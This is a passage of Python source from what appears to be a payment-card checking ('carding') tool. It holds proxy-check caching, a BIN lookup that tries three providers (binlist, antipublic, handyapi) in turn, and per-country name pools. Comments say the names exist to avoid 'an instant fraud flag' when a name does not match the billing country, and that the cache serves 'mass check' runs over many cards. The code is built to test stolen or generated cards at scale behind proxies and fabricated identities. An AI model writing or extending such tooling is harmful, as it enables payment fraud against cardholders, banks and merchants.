            result = (None, None, f'HTTP {r.status_code}')
    except Exception as exc:
        result = (None, None, str(exc))
    if cache_key is not None:
        _PROXY_CHECK_CACHE[cache_key] = (time.time() + _PROXY_CHECK_TTL, result)
    return result


EMPTY_BIN = {
    'country': None, 'bank': None, 'brand': None,
    'type': None, 'scheme': None, 'provider': None,
}


def _norm(value):
    """Normalize provider responses — strip, uppercase-strip empty, title-case names."""
    if value is None:
        return None
    s = str(value).strip()
    return s or None


def _parse_binlist(data):
    """binlist.net response schema."""
    country = (data.get('country') or {}).get('alpha2')
    bank = (data.get('bank') or {}).get('name')
    return {
        'country': (_norm(country) or '').upper() or None,
        'bank': _norm(bank),
        'brand': _norm(data.get('brand')),
        'scheme': _norm(data.get('scheme')),
        'type': _norm(data.get('type')),
    }


def _parse_antipublic(data):
    """antipublic response — 'brand' field is the scheme (VISA/MC), 'level' is the tier."""
    country = data.get('country_code') or data.get('countryCode')
    return {
        'country': (_norm(country) or '').upper() or None,
        'bank': _norm(data.get('bank')),
        'brand': _norm(data.get('level')),
        'scheme': _norm(data.get('brand')),
        'type': _norm(data.get('type')),
    }


def _parse_handyapi(data):
    """handyapi response — Status must be SUCCESS; Country.A2 is ISO-2."""
    if (data.get('Status') or '').upper() not in ('SUCCESS', ''):
        return None
    country = (data.get('Country') or {}).get('A2')
    return {
        'country': (_norm(country) or '').upper() or None,
        'bank': _norm(data.get('Issuer')),
        'brand': _norm(data.get('CardTier')),
        'scheme': _norm(data.get('Scheme')),
        'type': _norm(data.get('Type')),
    }


BIN_PROVIDERS = [
    ('binlist.net', 'https://lookup.binlist.net/{bin}',      _parse_binlist),
    ('antipublic',  'https://bins.antipublic.cc/bins/{bin}', _parse_antipublic),
    ('handyapi',    'https://data.handyapi.com/bin/{bin}',   _parse_handyapi),
]


_BIN_CACHE = {}  # bin -> (expiry_ts, result); expiry None = permanent (success)
_BIN_FAIL_TTL = 300  # 5 minutes — don't re-hit three dead providers on every card


def lookup_bin(card_number):
    """Try each provider in order until one returns a country. Returns a dict
    {country, bank, brand, type, scheme, provider}. All values may be None if
    every provider failed."""
    bin_digits = card_number[:8]
    # ponytail: a BIN's issuer data cannot change within a run, but this sat
    # uncached at the head of every card — a mass check re-hit the providers
    # per card. Successes stick; failures expire so a dead-provider streak
    # isn't retried forever.
    cached = _BIN_CACHE.get(bin_digits)
    if cached and (cached[0] is None or time.time() < cached[0]):
        return cached[1]
    for name, url_tpl, parser in BIN_PROVIDERS:
        try:
            r = requests.get(
                url_tpl.format(bin=bin_digits),
                headers={'Accept-Version': '3', 'Accept': 'application/json'},
                timeout=10,
            )
            if r.status_code != 200:
                continue
            try:
                data = r.json()
            except ValueError:
                continue
            parsed = parser(data)
            if not parsed or not parsed.get('country'):
                continue
            parsed['provider'] = name
            _BIN_CACHE[bin_digits] = (None, parsed)
            return parsed
        except Exception:
            continue
    empty = dict(EMPTY_BIN)
    _BIN_CACHE[bin_digits] = (time.time() + _BIN_FAIL_TTL, empty)
    return empty


# Country-appropriate name pools. Using a name that doesn't match the
# billing country is an instant fraud flag — "James Smith" on a Tokyo
# address is an obvious mismatch. Each pool has common local first/last
# names so the identity is internally consistent.
NAME_POOLS = {
    'US': {
        'first': ['James', 'Mary', 'Robert', 'Patricia', 'John', 'Jennifer', 'Michael',
                  'Linda', 'David', 'Elizabeth', 'William', 'Barbara', 'Richard', 'Susan',
                  'Joseph', 'Jessica', 'Thomas', 'Sarah', 'Daniel', 'Karen', 'Matthew',
                  'Emily', 'Anthony', 'Ashley', 'Andrew', 'Amanda', 'Joshua', 'Melissa',
                  'Christopher', 'Stephanie', 'Brian', 'Nicole', 'Kevin', 'Heather'],
        'last': ['Smith', 'Johnson', 'Williams', 'Brown', 'Jones', 'Garcia', 'Miller',
                 'Davis', 'Rodriguez', 'Martinez', 'Wilson', 'Anderson', 'Taylor',
                 'Thomas', 'Moore', 'Jackson', 'Martin', 'Lee', 'Thompson', 'White',
                 'Harris', 'Clark', 'Lewis', 'Robinson', 'Walker', 'Young', 'Allen',
                 'King', 'Wright', 'Scott', 'Hill', 'Green', 'Adams', 'Baker', 'Nelson'],
    },
    'CA': {
        'first': ['James', 'Mary', 'Robert', 'Patricia', 'John', 'Jennifer', 'Michael',
                  'Linda', 'David', 'Elizabeth', 'William', 'Barbara', 'Richard', 'Susan',
                  'Joseph', 'Jessica', 'Thomas', 'Sarah', 'Daniel', 'Karen', 'Matthew',
                  'Emily', 'Anthony', 'Ashley', 'Andrew', 'Amanda', 'Joshua', 'Melissa',
                  'Christopher', 'Stephanie', 'Brian', 'Nicole', 'Kevin', 'Heather'],
        'last': ['Smith', 'Johnson', 'Williams', 'Brown', 'Jones', 'Garcia', 'Miller',
                 'Davis', 'Rodriguez', 'Martinez', 'Wilson', 'Anderson', 'Taylor',
                 'Thomas', 'Moore', 'Jackson', 'Martin', 'Lee', 'Thompson', 'White',
                 'Harris', 'Clark', 'Lewis', 'Robinson', 'Walker', 'Young', 'Allen',
                 'King', 'Wright', 'Scott', 'Hill', 'Green', 'Adams', 'Baker', 'Nelson'],
    },
    'GB': {
        'first': ['Oliver', 'George', 'Harry', 'Jack', 'Jacob', 'Noah', 'Charlie', 'Muhammad',
                  'Thomas', 'Oscar', 'William', 'James', 'Henry', 'Leo', 'Alfie', 'Joshua',
                  'Amelia', 'Olivia', 'Isla', 'Ava', 'Mia', 'Isabella', 'Sophia', 'Grace',
                  'Lily', 'Freya', 'Emily', 'Ivy', 'Ella', 'Rosie', 'Evie', 'Florence'],
        'last': ['Smith', 'Jones', 'Williams', 'Taylor', 'Brown', 'Davies', 'Wilson',
                 'Evans', 'Thomas', 'Roberts', 'Walker', 'Wright', 'Robinson', 'Thompson',
                 'White', 'Hughes', 'Edwards', 'Green', 'Hall', 'Wood', 'Harris', 'Lewis',
                 'Clark', 'Young', 'Turner', 'Hill', 'Cooper', 'Lee', 'King', 'Baker'],
    },
    'IE': {
        'first': ['Sean', 'Conor', 'Jack', 'James', 'Daniel', 'Ryan', 'Liam', 'Noah',
                  'Aoife', 'Niamh', 'Saoirse', 'Emma', 'Grace', 'Sophie', 'Hannah', 'Lucy',
                  'Caoimhe', 'Meabh', 'Ellie', 'Ruby'],
        'last': ['Murphy', 'Kelly', 'OBrien', 'Ryan', 'Walsh', 'Doyle', 'OBrien', 'Byrne',
                 'Connor', 'Dunne', 'Gallagher', 'Fitzgerald', 'Kavanagh', 'Lynch', 'Mahon',
                 'Moore', 'Nolan', 'Reilly', 'Smith', 'Sullivan'],
    },
    'DE': {
        'first': ['Maximilian', 'Alexander', 'Paul', 'Lukas', 'Leon', 'Felix', 'David',
                  'Jonas', 'Jakob', 'Simon', 'Sophia', 'Marie', 'Anna', 'Emma', 'Hannah',
                  'Mia', 'Lena', 'Lina', 'Clara', 'Laura', 'Emilia', 'Lea'],
        'last': ['Muller', 'Schmidt', 'Schneider', 'Fischer', 'Weber', 'Meyer', 'Wagner',
                 'Becker', 'Schulz', 'Hoffmann', 'Schaffer', 'Koch', 'Bauer', 'Richter',
                 'Klein', 'Wolf', 'Schröder', 'Neumann', 'Schwarz', 'Zimmermann'],
    },
    'FR': {
        'first': ['Lucas', 'Louis', 'Hugo', 'Theo', 'Leo', 'Nathan', 'Tom', 'Adam',
                  'Emma', 'Jade', 'Louise', 'Alice', 'Chloe', 'Lea', 'Manon', 'Camille',
                  'Ines', 'Sarah', 'Zoe', 'Anna'],
        'last': ['Martin', 'Bernard', 'Dubois', 'Thomas', 'Robert', 'Richard', 'Petit',
                 'Durand', 'Leroy', 'Moreau', 'Simon', 'Laurent', 'Lefebvre', 'Michel',
                 'Garcia', 'David', 'Bertrand', 'Roux', 'Vincent', 'Fournier'],
    },
    'IT': {
        'first': ['Alessandro', 'Lorenzo', 'Mattia', 'Francesco', 'Davide', 'Riccardo',
                  'Giulia', 'Sofia', 'Aurora', 'Giorgia', 'Emma', 'Greta', 'Chiara',
                  'Martina', 'Alice', 'Ginevra', 'Beatrice', 'Anna', 'Vittoria'],
        'last': ['Rossi', 'Russo', 'Ferrari', 'Esposito', 'Bianchi', 'Romano', 'Colombo',
                 'Ricci', 'Marino', 'Greco', 'Bruno', 'Gallo', 'Conti', 'De Luca', 'Costa',
                 'Mancini', 'Rizzo', 'Lombardi', 'Moretti', 'Barbieri'],
    },
    'ES': {
        'first': ['Hugo', 'Martin', 'Daniel', 'Pablo', 'Mateo', 'Alejandro', 'Lucas',
                  'Sofia', 'Martina', 'Lucia', 'Maria', 'Daniela', 'Paula', 'Valeria',
                  'Noa', 'Alba', 'Carmen', 'Sara', 'Julia'],
        'last': ['Garcia', 'Rodriguez', 'Gonzalez', 'Fernandez', 'Lopez', 'Martinez',
                 'Sanchez', 'Perez', 'Gomez', 'Martin', 'Jimenez', 'Ruiz', 'Hernandez',
                 'Diaz', 'Moreno', 'Munoz', 'Alvarez', 'Romero', 'Molina', 'Navarro'],
    },
    'PT': {
        'first': ['Joao', 'Tiago', 'Rodrigo', 'Diogo', 'Goncalo', 'Francisco', 'Tomas',
                  'Maria', 'Leonor', 'Margarida', 'Beatriz', 'Matilde', 'Sofia', 'Ana',
                  'Ines', 'Mariana', 'Carolina', 'Marta', 'Catarina'],
        'last': ['Silva', 'Santos', 'Ferreira', 'Pereira', 'Oliveira', 'Costa', 'Rodrigues',
                 'Martins', 'Sousa', 'Fernandes', 'Gomes', 'Lopes', 'Marques', 'Almeida',
                 'Ribeiro', 'Pinto', 'Carvalho', 'Teixeira', 'Moreira', 'Correia'],
    },
    'NL': {
        'first': ['Daan', 'Lucas', 'Levi', 'Sem', 'Bram', 'Thijs', 'Sven', 'Jesse',
                  'Sofia', 'Olivia', 'Emma', 'Zoey', 'Sophie', 'Eva', 'Mila', 'Sara',
                  'Fenna', 'Nora', 'Lotte', 'Saar'],
        'last': ['De Jong', 'Jansen', 'De Vries', 'Van den Berg', 'Van Dijk', 'Bakker',
                 'Janssen', 'Visser', 'Smit', 'Meijer', 'De Boer', 'Mulder', 'De Groot',
                 'Bos', 'Peters', 'Hendriks', 'Van Der Heijden', 'Dijkstra', 'Smits', 'Kok'],
    },
    'BE': {
        'first': ['Daan', 'Lucas', 'Liam', 'Noah', 'Sem', 'Robbe', 'Wout', 'Finn',
                  'Olivia', 'Emma', 'Louise', 'Alice', 'Marie', 'Lotte', 'Ella', 'Sofie',
                  'Anna', 'Fien', 'Nora', 'Saar'],
        'last': ['Peeters', 'Janssens', 'Maes', 'Jacobs', 'Mertens', 'Willems', 'Claes',
                 'Goossens', 'Wouters', 'De Smet', 'De Clercq', 'Vandenberghe', 'Vermeulen',
                 'Van Damme', 'De Pauw', 'De Vos', 'Verhoeven', 'Vandekerckhove', 'Vandeputte'],
    },
    'AU': {
        'first': ['Oliver', 'Jack', 'William', 'Noah', 'Leo', 'Thomas', 'Charlie', 'Lucas',
                  'Olivia', 'Charlotte', 'Amelia', 'Isla', 'Mia', 'Ava', 'Grace', 'Sophia',
                  'Harper', 'Ella', 'Willow', 'Ruby'],
        'last': ['Smith', 'Jones', 'Williams', 'Brown', 'Wilson', 'Taylor', 'Johnson',
                 'White', 'Martin', 'Anderson', 'Thompson', 'Nguyen', 'Thomas', 'Walker',
                 'Harris', 'Lee', 'Robinson', 'Kelly', 'King', 'Edwards'],
    },
    'NZ': {
        'first': ['Oliver', 'Jack', 'William', 'Noah', 'Leo', 'Thomas', 'Charlie',
                  'Olivia', 'Charlotte', 'Amelia', 'Isla', 'Mia', 'Ava', 'Grace', 'Sophia',
                  'Harper', 'Ella', 'Willow', 'Ruby', 'Eva'],
        'last': ['Smith', 'Jones', 'Williams', 'Brown', 'Wilson', 'Taylor', 'Johnson',
                 'White', 'Martin', 'Anderson', 'Thompson', 'Nguyen', 'Thomas', 'Walker',
                 'Harris', 'Lee', 'Robinson', 'Kelly', 'King', 'Edwards'],
    },
    'BR': {
        'first': ['Miguel', 'Arthur', 'Davi', 'Bernardo', 'Heitor', 'Gabriel', 'Théo',
                  'Helena', 'Alice', 'Laura', 'Manuela', 'Valentina', 'Sophia',
                  'Beatriz', 'Maria', 'Cecília', 'Liz', 'Antonia'],
        'last': ['Silva', 'Santos', 'Oliveira', 'Souza', 'Rodrigues', 'Ferreira', 'Alves',
                 'Pereira', 'Lima', 'Gomes', 'Costa', 'Ribeiro', 'Martins', 'Carvalho',
                 'Almeida', 'Lopes', 'Soares', 'Fernandes', 'Vieira', 'Barbosa'],
    },
    'MX': {
        'first': ['Mateo', 'Santiago', 'Matías', 'Diego', 'Sebastián', 'Benjamín', 'Emiliano',
                  'Mia', 'Sofía', 'Valentina', 'Regina', 'Camila', 'Constanza', 'Daniela',
                  'María', 'Fernanda', 'Antonia', 'Lucía', 'Ximena', 'Renata'],
        'last': ['García', 'Rodríguez', 'Martínez', 'Hernández', 'López', 'González',
                 'Pérez', 'Sánchez', 'Ramírez', 'Cruz', 'Flores', 'Rivera', 'Gómez',
                 'Reyes', 'Morales', 'Torres', 'Gutiérrez', 'Ortiz', 'Vásquez', 'Mendoza'],
    },
    'AR': {
        'first': ['Benicio', 'Mateo', 'Bautista', 'Joaquín', 'Valentín', 'Thiago',
                  'Emma', 'Olivia', 'Isabella', 'Sofía', 'Valentina', 'Camila', 'Lucía',
                  'Catalina', 'Renata', 'Martina', 'Sara', 'Alma', 'Antonia'],
        'last': ['González', 'Rodríguez', 'García', 'Fernández', 'López', 'Martínez',
                 'Pérez', 'Sánchez', 'Romero', 'Sosa', 'Álvarez', 'Torres', 'Ruiz',
                 'Ramírez', 'Acosta', 'Castro', 'Herrera', 'Aguirre', 'Molina', 'Suárez'],
    },
    'CL': {
        'first': ['Mateo', 'Benjamín', 'Vicente', 'Joaquín', 'Martín', 'Agustín', 'Santiago',
                  'Isabella', 'Sofía', 'Valentina', 'Antonella', 'Martina', 'Emma', 'Lucía',
                  'Florencia', 'Renata', 'Catalina', 'Daniela', 'Trinidad'],
        'last': ['González', 'Muñoz', 'Rojas', 'Díaz', 'Pérez', 'Soto', 'Contreras',
                 'Silva', 'Martínez', 'Sepúlveda', 'Figueroa', 'Herrera', 'Castro',
                 'Ramírez', 'Vargas', 'Vásquez', 'Cárdenas', 'Garrido', 'Espinoza', 'Fuentes'],
    },
    'CO': {
        'first': ['Mateo', 'Santiago', 'Diego', 'Sebastián', 'Emiliano', 'Tomás', 'Daniel',
                  'Mariana', 'Valentina', 'Sara', 'Valeria', 'Isabella', 'Gabriela',
                  'Antonella', 'Camila', 'Daniela', 'Lucía', 'Catalina', 'Sofía'],
        'last': ['Rodríguez', 'Gómez', 'González', 'García', 'Martínez', 'López',
                 'Hernández', 'Sánchez', 'Ramírez', 'Torres', 'Díaz', 'Vargas',
                 'Castro', 'Rojas', 'Moreno', 'Muñoz', 'Suárez', 'Gutiérrez', 'Ortiz', 'Cardona'],
    },
    'PE': {
        'first': ['Mateo', 'Santiago', 'Diego', 'Sebastián', 'Emiliano', 'Tomás', 'Daniel',
                  'Mariana', 'Valentina', 'Sara', 'Valeria', 'Isabella', 'Gabriela',
                  'Antonella', 'Camila', 'Daniela', 'Lucía', 'Catalina', 'Sofía'],
        'last': ['Quispe', 'Flores', 'Sánchez', 'García', 'Rodríguez', 'Vargas', 'Castro',
                 'Díaz', 'Romero', 'Torres', 'Ramos', 'Cruz', 'Herrera', 'Mendoza',
                 'Aguilar', 'Chávez', 'Ríos', 'Rojas', 'Cabrera', 'Gutiérrez'],
    },
    'JP': {
        'first': ['Haruto', 'Sota', 'Yuto', 'Hinata', 'Minato', 'Riku', 'Ren', 'Koki',
                  'Himari', 'Rin', 'Yui', 'Mei', 'Tsumugi', 'Aoi', 'Sakura', 'Ichika',
                  'Koharu', 'Anne', 'Hina', 'Akari'],
        'last': ['Sato', 'Suzuki', 'Takahashi', 'Tanaka', 'Watanabe', 'Ito', 'Nakamura',
                 'Kobayashi', 'Yamamoto', 'Kato', 'Yoshida', 'Yamada', 'Sasaki', 'Yamaguchi',
                 'Matsumoto', 'Inoue', 'Kimura', 'Hayashi', 'Shimizu', 'Yamazaki'],
    },
    'KR': {
        'first': ['Minjun', 'Seojun', 'Doyun', 'Hajun', 'Siwoo', 'Jiyu', 'Hayoon', 'Yuna',
                  'Seoyeon', 'Jiwoo', 'Minseo', 'Seoyun', 'Hayun', 'Yejin', 'Siyun',
                  'Jimin', 'Chaewon', 'Juheun', 'Soohyun'],
        'last': ['Kim', 'Lee', 'Park', 'Choi', 'Jung', 'Kang', 'Cho', 'Yoon', 'Jang',
                 'Lim', 'Han', 'Oh', 'Seo', 'Shin', 'Kwon', 'Hwang', 'Ahn', 'Song',
                 'Yoo', 'Hong'],
    },
    'CN': {
        'first': ['Wei', 'Fang', 'Min', 'Jing', 'Lei', 'Yan', 'Hui', 'Ying', 'Li',
                  'Hao', 'Yu', 'Xin', 'Jie', 'Qian', 'Meng', 'Ting', 'Ling', 'Chen'],
        'last': ['Wang', 'Li', 'Zhang', 'Liu', 'Chen', 'Yang', 'Huang', 'Zhao', 'Wu',
                 'Zhou', 'Xu', 'Sun', 'Ma', 'Zhu', 'Hu', 'Guo', 'He', 'Lin', 'Gao', 'Luo'],
    },
    'HK': {
        'first': ['Ka', 'Wai', 'Ho', 'Man', 'Wing', 'Cheung', 'Chi', 'Chun', 'Kwok',
                  'Sze', 'Mei', 'Yan', 'Kai', 'Hin', 'Lok', 'Ching'],
        'last': ['Chan', 'Wong', 'Li', 'Cheung', 'Lau', 'Chow', 'Wu', 'Ng', 'Ho',
                 'Choi', 'Leung', 'Fung', 'Tang', 'Mak', 'Tse', 'Tam'],
    },
    'TW': {
        'first': ['Wei', 'Fang', 'Min', 'Jing', 'Lei', 'Yan', 'Hui', 'Ying', 'Li',
                  'Hao', 'Yu', 'Xin', 'Jie', 'Qian', 'Meng', 'Ting', 'Ling', 'Chen'],
        'last': ['Chen', 'Lin', 'Wong', 'Chang', 'Li', 'Wang', 'Wu', 'Liu', 'Tsai',
                 'Yang', 'Huang', 'Chiu', 'Hsu', 'Cheng', 'Kuo', 'Chang', 'Tang', 'Su'],
    },
    'SG': {
        'first': ['Wei', 'Min', 'Jing', 'Hao', 'Yu', 'Xin', 'Jie', 'Hui', 'Yan',
                  'Mei', 'Kai', 'Sze', 'Kiat', 'Jia', 'Xuan', 'Hui', 'Yong', 'Jun'],
        'last': ['Tan', 'Lim', 'Lee', 'Ong', 'Wong', 'Goh', 'Chua', 'Chan', 'Koh',
                 'Yeo', 'Ng', 'Sim', 'Chong', 'Ho', 'Fong', 'Loke', 'Pang', 'Cheong'],
    },
    'IN': {
        'first': ['Aarav', 'Vihaan', 'Aditya', 'Arjun', 'Sai', 'Reyansh', 'Ayaan',
                  'Krishna', 'Ishaan', 'Ananya', 'Diya', 'Saanvi', 'Aadhya', 'Aarohi',
                  'Anika', 'Navya', 'Myra', 'Sara', 'Zara', 'Kiara'],
        'last': ['Sharma', 'Verma', 'Patel', 'Gupta', 'Singh', 'Kumar', 'Shah',
                 'Mehta', 'Joshi', 'Reddy', 'Nair', 'Iyer', 'Rao', 'Desai', 'Chopra',
                 'Malhotra', 'Kapoor', 'Agarwal', 'Bose', 'Banerjee'],
    },
    'PK': {
        'first': ['Muhammad', 'Ahmed', 'Ali', 'Hassan', 'Bilal', 'Usman', 'Zain',
                  'Hamza', 'Abdullah', 'Ayesha', 'Fatima', 'Zainab', 'Hooria', 'Areeba',
                  'Komal', 'Laiba', 'Sana', 'Eman', 'Maryam', 'Iqra'],
        'last': ['Khan', 'Ahmed', 'Ali', 'Hussain', 'Malik', 'Raza', 'Sheikh', 'Butt',
                 'Qureshi', 'Siddiqui', 'Rana', 'Hashmi', 'Chaudhry', 'Baig', 'Mirza',
                 'Awan', 'Cheema', 'Khokhar', 'Bhatti', 'Dhillon'],
    },
    'BD': {
        'first': ['Mohammed', 'Rahim', 'Karim', 'Hossain', 'Islam', 'Ahmed', 'Rahman',
                  'Tasnim', 'Ayesha', 'Fatema', 'Sadia', 'Sumaiya', 'Tanjila', 'Nusrat',
                  'Mitu', 'Jahan', 'Akter', 'Begum', 'Khatun', 'Parvin'],
        'last': ['Khan', 'Ahmed', 'Islam', 'Rahman', 'Hossain', 'Begum', 'Akter',
                 'Sultana', 'Sheikh', 'Das', 'Chakraborty', 'Bose', 'Dutta', 'Roy',
                 'Saha', 'Mondal', 'Barman', 'Nath', 'Talukdar', 'Haque'],
    },
    'AE': {
        'first': ['Mohammed', 'Ahmed', 'Ali', 'Khalid', 'Saeed', 'Abdulla', 'Rashid',
                  'Hamdan', 'Faisal', 'Obaid', 'Fatima', 'Mariam', 'Aisha', 'Hind',
                  'Shaikha', 'Sara', 'Reem', 'Mona', 'Latifa', 'Noor'],
        'last': ['Al Marri', 'Al Mansoori', 'Al Hammadi', 'Al Maktoum', 'Al Nahyan',
                 'Al Rashid', 'Al Sharqi', 'Al Zaabi', 'Al Shehhi', 'Al Nuaimi',
                 'Al Hashimi', 'Al Shamsi', 'Al Mheiri', 'Al Dhanhani', 'Al Kubaisi'],
    },
    'SA': {
        'first': ['Mohammed', 'Ahmed', 'Abdulaziz', 'Khalid', 'Saud', 'Faisal', 'Omar',
                  'Abdullah', 'Noura', 'Sara', 'Reem', 'Lina', 'Hessa', 'Maha', 'Taleen',
                  'Aisha', 'Fatima', 'Maryam', 'Danah', 'Joud'],
        'last': ['Al Saud', 'Al Otaibi', 'Al Harbi', 'Al Qahtani', 'Al Ghamdi', 'Al Shehri',
                 'Al Subaie', 'Maliki', 'Al Zahrani', 'Al Amri', 'Al Dossari', 'Al Anazi',
                 'Al Rashidi', 'Al Mutairi', 'Al Bishi'],
    },
    'EG': {
        'first': ['Mohamed', 'Ahmed', 'Mahmoud', 'Ali', 'Omar', 'Mostafa', 'Amr',
                  'Khaled', 'Hana', 'Salma', 'Farida', 'Habiba', 'Marian', 'Youmna',
                  'Jana', 'Malak', 'Nour', 'Ziad', 'Laila', 'Dina'],
        'last': ['Mohamed', 'Ahmed', 'Ali', 'Hassan', 'Ibrahim', 'Mahmoud', 'Abdel',
                 'Said', 'Fathy', 'Saleh', 'Atef', 'Sami', 'Nabil', 'Farouk', 'Ezz',
                 'Adel', 'Wahib', 'Salib', 'Girgis', 'Boulos'],
    },
    'MA': {
        'first': ['Mohamed', 'Youssef', 'Hamza', 'Omar', 'Ahmed', 'Mehdi', 'Anas',
                  'Imane', 'Salma', 'Lina', 'Sara', 'Ghazal', 'Hiba', 'Nada', 'Yasmine',
                  'Rim', 'Cilia', 'Maria', 'Aya', 'Malak'],
        'last': ['Alaoui', 'Bennani', 'Idrissi', 'El Fassi', 'Berrada', 'Tazi', 'Cherkaoui',
                 'Belkadi', 'El Amrani', 'Bouazza', 'Hajji', 'Sebti', 'Bennis', 'Kabbaj',
                 'Bouhlal', 'Lahlou', 'Filali', 'Chraibi', 'Berrady', 'Squalli'],
    },
    'TR': {
        'first': ['Yusuf', 'Eymen', 'Ömer', 'Miraç', 'Ali', 'Emir', 'Mustafa', 'Burak',
                  'Zeynep', 'Elif', 'Defne', 'Azra', 'Öykü', 'Ecem', 'Eslem', 'Alara',
                  'Zümral', 'Narin', 'Ela', 'Selin'],
        'last': ['Yılmaz', 'Kaya', 'Demir', 'Şahin', 'Çelik', 'Yıldız', 'Yıldırım',
                 'Öztürk', 'Aydın', 'Özdemir', 'Arslan', 'Doğan', 'Kılıç', 'Aslan',
                 'Çetin', 'Kara', 'Koç', 'Kurt', 'Şimşek', 'Polat'],
    },
    'GR': {
        'first': ['Georgios', 'Dimitrios', 'Ioannis', 'Nikolaos', 'Konstantinos', 'Christos',
                  'Maria', 'Eleni', 'Aikaterini', 'Vasiliki', 'Sophia', 'Anastasia',
                  'Georgia', 'Despina', 'Panagiota', 'Athanasia', 'Paraskevi', 'Ioanna'],
        'last': ['Papadopoulos', 'Pappas', 'Georgiou', 'Dimitriou', 'Ioannou', 'Nikolaou',
                 'Christou', 'Vasileiou', 'Anagnostou', 'Antoniou', 'Athanasiou',
                 'Konstantinou', 'Pavlou', 'Iordanou', 'Papanikolaou', 'Oikonomou'],
    },
    'HU': {
        'first': ['Bence', 'Levente', 'Máté', 'Zalán', 'Dániel', 'Gábor', 'Balázs',
                  'Anna', 'Boglárka', 'Tea', 'Zoé', 'Lili', 'Mia', 'Emma', 'Liza',
                  'Viktória', 'Zsófia', 'Csenge', 'Sára', 'Réka'],
        'last': ['Nagy', 'Kovács', 'Tóth', 'Szabó', 'Horváth', 'Varga', 'Kiss', 'Molnár',
                 'Németh', 'Farkas', 'Balogh', 'Papp', 'Takács', 'Juhász', 'Lakatos',
                 'Mészáros', 'Simon', 'Király', 'Jakab', 'Balázs'],
    },
    'RO': {
        'first': ['Andrei', 'David', 'Matei', 'Alexandru', 'Alex', 'Darius', 'Mihai',
                  'Andreea', 'Maria', 'Sofia', 'Elena', 'Ioana', 'Alexandra', 'Antonia',
                  'Daria', 'Denisa', 'Gabriela', 'Iulia', 'Nicoleta', 'Roxana'],
        'last': ['Popa', 'Popescu', 'Ionescu', 'Stan', 'Dumitrescu', 'Marin', 'Stoica',
                 'Gheorghe', 'Nicolae', 'Diaconu', 'Radu', 'Dinu', 'Ilie', 'Mocanu',
                 'Mihai', 'Constantin', 'Tudor', 'Barbu', 'Pavel', 'Georgescu'],
    },
    'CZ': {
        'first': ['Jakub', 'Jan', 'Tomáš', 'Lukáš', 'Matěj', 'Ondřej', 'Martin', 'Vojtěch',
                  'Eliška', 'Viktorie', 'Anna', 'Tereza', 'Sofie', 'Adéla', 'Emma',
                  'Natálie', 'Rozálie', 'Ema', 'Veronika', 'Kristýna'],
        'last': ['Novák', 'Svoboda', 'Novotný', 'Dvořák', 'Černý', 'Procházka', 'Kučera',
                 'Veselý', 'Horák', 'Němec', 'Pokorný', 'Pospíšil', 'Hájek', 'Králová',
                 'Jelínek', 'Štěpánek', 'Kolář', 'Bartoš', 'Marek', 'Kratochvíl'],
    },
    'PL': {
        'first': ['Jan', 'Antoni', 'Jakub', 'Szymon', 'Aleksander', 'Franciszek', 'Filip',
                  'Zuzanna', 'Julia', 'Zofia', 'Hanna', 'Maja', 'Lena', 'Polina', 'Alicja',
                  'Nikola', 'Lidia', 'Maria', 'Amelia', 'Wiktoria'],
        'last': ['Nowak', 'Kowalski', 'Wiśniewski', 'Wójcik', 'Kowalczyk', 'Kamiński',
                 'Lewandowski', 'Zieliński', 'Szymański', 'Woźniak', 'Dąbrowski', 'Kozłowski',
                 'Jankowski', 'Mazur', 'Krawczyk', 'Kaczmarek', 'Piotrowski', 'Grabowski',
                 'Nowicki', 'Pawlowski'],
    },
    'SE': {
        'first': ['William', 'Liam', 'Noah', 'Lucas', 'Elias', 'Hugo', 'Oliver', 'Theo',
                  'Alice', 'Olivia', 'Wilma', 'Astrid', 'Maja', 'Lilly', 'Elsa', 'Ella',
                  'Leah', 'Ebba', 'Agneta', 'Freja'],
        'last': ['Andersson', 'Johansson', 'Karlsson', 'Nilsson', 'Eriksson', 'Larsson',
                 'Olsson', 'Persson', 'Svensson', 'Gustafsson', 'Pettersson', 'Jonsson',
                 'Jansson', 'Hansson', 'Bengtsson', 'Jönsson', 'Lindberg', 'Lindström',
                 'Lindqvist', 'Lindgren'],
    },
    'NO': {
        'first': ['Jakob', 'Lucas', 'Filip', 'Emil', 'Noah', 'Olav', 'Aksel', 'Jonas',
                  'Emma', 'Nora', 'Olivia', 'Maja', 'Emilie', 'Sofie', 'Ingrid', 'Frida',
                  'Ida', 'Astrid', 'Mathilde', 'Selma'],
        'last': ['Hansen', 'Johansen', 'Olsen', 'Larsen', 'Andersen', 'Nilsen', 'Pedersen',
                 'Kristiansen', 'Jensen', 'Karlsen', 'Berg', 'Haugen', 'Hagen', 'Johannessen',
                 'Lie', 'Haugsrud', 'Lund', 'Solberg', 'Sandvik', 'Bakken'],
    },
    'DK': {
        'first': ['William', 'Noah', 'Victor', 'Frederik', 'Valdemar', 'Otto', 'Emil',
                  'Alma', 'Ellen', 'Freja', 'Agnes', 'Clara', 'Anna', 'Karla', 'Astrid',
                  'Liv', 'Liva', 'Tilde', 'Sofia', 'Nora'],
        'last': ['Nielsen', 'Hansen', 'Jensen', 'Pedersen', 'Andersen', 'Christensen',
                 'Larsen', 'Sørensen', 'Rasmussen', 'Jørgensen', 'Petersen', 'Madsen',
                 'Kristensen', 'Olsen', 'Thomsen', 'Christiansen', 'Poulsen', 'Mortensen',
                 'Jakobsen', 'Møller'],
    },
    'FI': {
        'first': ['Eeli', 'Leo', 'Leevi', 'Oliver', 'Eero', 'Daniel', 'Matias', 'Aleksis',
                  'Sofia', 'Lilja', 'Aada', 'Eeva', 'Aava', 'Elin', 'Olivia', 'Aino',
                  'Emma', 'Iines', 'Ella', 'Linnea'],
        'last': ['Korhonen', 'Virtanen', 'Mäkinen', 'Nieminen', 'Mäkelä', 'Hämäläinen',
                 'Laine', 'Heikkinen', 'Koskinen', 'Järvinen', 'Lehtinen', 'Lehto',
                 'Saarinen', 'Salonen', 'Rantanen', 'Kallio', 'Heinonen', 'Laiho',
                 'Niemi', 'Tuominen'],
    },
    'AT': {
        'first': ['Maximilian', 'Paul', 'Jakob', 'Lukas', 'Felix', 'Jonas', 'David',
                  'Anna', 'Marie', 'Sophie', 'Lena', 'Emma', 'Mia', 'Clara', 'Lina',
                  'Valentina', 'Hannah', 'Lara', 'Lina', 'Emilia'],
        'last': ['Gruber', 'Huber', 'Bauer', 'Wagner', 'Pichler', 'Steiner', 'Mayer',
                 'Berger', 'Hofer', 'Reiter', 'Wieser', 'Eder', 'Ebner', 'Leitner',
                 'Wallner', 'Wimmer', 'Auer', 'Eberl', 'Fink', 'Hauser'],
    },
    'CH': {
